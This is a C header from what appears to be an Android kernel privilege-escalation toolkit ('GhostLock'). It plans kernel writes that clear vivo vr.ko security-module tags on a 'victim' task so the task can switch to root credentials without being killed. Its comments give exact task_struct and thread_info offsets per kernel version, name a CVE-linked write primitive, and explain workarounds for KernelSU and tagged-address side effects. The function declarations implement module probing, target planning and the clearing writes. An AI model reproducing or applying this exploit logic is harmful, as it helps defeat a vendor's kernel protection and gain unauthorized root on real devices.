/* GhostLock — the vivo vr.ko per-task tag clear, one shared policy.
 *
 * Two code paths must untag the victim task before it changes credentials:
 * the GhostLock backend (C++, stage W2b) and the timer tool (CVE-2026-98260,
 * standalone C). The module's cred hook evaluates a credential only when tag
 * A is already 0, so an already-tagged task keeps both tags; its sys_exit
 * rule then kills it at syscall return when both tags are set with euid or
 * fsuid 0, or when exactly one tag is set (xor branch). Only the exploit's
 * own write can clear the tags; the policy and target addresses live here
 * once, and each caller supplies its own 8-byte zero-write vehicle.
 *
 * On 6.x (where the tag core exists) the clear is TWO 8-byte zero writes:
 *   1. task+0x00  thread_info.flags  tag A at +0x4 (6.1) or +0x6 (6.6/6.12),
 *                  plus TIF_SYSCALL_TRACEPOINT and TIF_TAGGED_ADDR (the
 *                  caller restores TIF_TAGGED_ADDR via prctl).
 *   2. task+0x2c  tag B byte         writes tag B (0x2c), tail padding
 *                  (0x2d..0x2f) and task->__state (u32 at 0x30) with 0.
 *
 * Why not the aligned (0x2c & ~7) = task+0x28 window: on 6.x that window is
 * u32 thread_info.cpu (live scheduler field, task_cpu()); zeroing cpu hung
 * a 6.12.69 test and froze/slowed 6.12 runs. The +0x2c window leaves cpu
 * untouched. Its +0x30..+0x33 overlap (__state) is safe ONLY while the
 * victim is running in EL0 (TASK_RUNNING = 0, so writing 0 writes its
 * existing value): both callers hold the victim in its no-syscall userspace
 * spin for the duration of vrko_clear(). With tags at (0,0) it no longer
 * matters that KernelSU's tp_marker later re-sets TIF_SYSCALL_TRACEPOINT
 * on shell/init/allowlisted tasks (issue #93: flags-only left (0,1), and
 * tp_marker set 0x400 -> xor-kill do_exit from syscall_trace_exit).
 *
 * Layout verified via BTF on 6.1.145, 6.6.127 and 6.12.58: thread_info size
 * 0x30, flags u64 at 0, u32 cpu at +0x28, +0x2c..+0x2f tail padding, __state
 * u32 at task+0x30. On 5.10 thread_info has addr_limit at +0x08 and ends
 * with scs_sp at +0x28 (no cpu), and +0x2c would hit the upper half of
 * scs_sp — so tagb is NEVER planned when kernel_major < 6 (auto also stays
 * off on <6; forced on on <6 does flags-only only).
 *
 * There is no read-back: the write vehicle cannot verify a zero landed. A
 * caller that sees a failure must not release the task into a syscall
 * return (the task would still be tagged). */

#ifndef GHOSTLOCK_VRKO_TAG_H
#define GHOSTLOCK_VRKO_TAG_H

#include <stdio.h>

#ifdef __cplusplus
extern "C" {
#endif

/* The numeric values match config::VrKoMode; runtime_config.h asserts it. */
enum {
    VRKO_MODE_AUTO = 0,
    VRKO_MODE_ON = 1,
    VRKO_MODE_OFF = 2
};

struct vrko_probe {
    int readable;  /* /proc/modules was opened */
    int present;   /* a vr module is loaded (unreadable => assumed loaded) */
    char name[64]; /* the module's /proc/modules name, path-safe bytes only */
};

struct vrko_decision {
    int clear;         /* effective */
    int recommended;   /* present && major >= 6 */
    int major;
    const char *reason; /* "auto-no-module" | "auto-kernel-major" |
                           "auto-recommended" | "user-on" | "user-off" */
};

struct vrko_targets {
    unsigned long long flags_word; /* task + 0x0 */
    unsigned long long tagb_word;  /* task + 0x2c when write_tagb, else 0 */
    int write_tagb;                /* 1 only when kernel_major >= 6 */
};

enum {
    VRKO_CLEAR_OK = 0,
    VRKO_CLEAR_FLAGS_FAILED = 1,
    VRKO_CLEAR_TAGB_FAILED = 2
};

/* Lenient tri-state: on/1/true and off/0/false are explicit; anything else
 * (including NULL) is Auto. */
int vrko_mode_parse(const char *s);
const char *vrko_mode_name(int mode);

/* "6.6.127-android15-…" -> 6; a non-numeric prefix (or NULL) -> 0. */
int vrko_major_from_release(const char *release);

/* Scan an open /proc/modules stream for the first vr* module. The caller
 * owns `present` (scan only raises it) and `readable`. */
void vrko_scan_modules(FILE *f, struct vrko_probe *p);

/* Open /proc/modules; an open failure means readable=0 and present=1. */
void vrko_probe_modules(struct vrko_probe *p);

/* User choice against the recommendation. On/Off are final. */
struct vrko_decision vrko_decide(int mode, int major, const struct vrko_probe *p);

/* Plan the 8-byte zero-write targets. tagb is emitted only for kernel_major >= 6;
 * callers writing tagb must keep the victim in its userspace spin (TASK_RUNNING). */
void vrko_plan(unsigned long long task, int kernel_major,
               struct vrko_targets *t);

/* Write flags_word first, then tagb_word when write_tagb. write_zero returns 0 on
 * success, non-zero on failure; labels "VR: flags+tagA" and "VR: tagB". */
int vrko_clear(const struct vrko_targets *t,
               int (*write_zero)(void *ctx, unsigned long long addr, const char *what),
               void *ctx);

/* The 8-byte zero also clears TIF_TAGGED_ADDR (thread_info.flags bit 26 on
 * arm64). A process whose allocator hands out top-byte-tagged heap pointers
 * (bionic Scudo with the tagged-address ABI / MTE) then fails access_ok() on
 * every heap pointer carried into a syscall (read/fstat buffers, paths) with
 * EFAULT, while stack and literal pointers keep working. The cleared task must
 * save its tagged-address control before the write lands and restore it with
 * prctl afterwards, before its next buffer-bearing syscall: the restore sets
 * only bit 26, leaving tag A and the syscall-tracepoint bit clear. Both
 * return/preserve errno; save returns 0 when the ABI was not enabled (or the
 * kernel lacks it), in which case restore is a no-op. */
long vrko_tagged_addr_save(void);
void vrko_tagged_addr_restore(long saved);

#ifdef __cplusplus
}
#endif

#endif
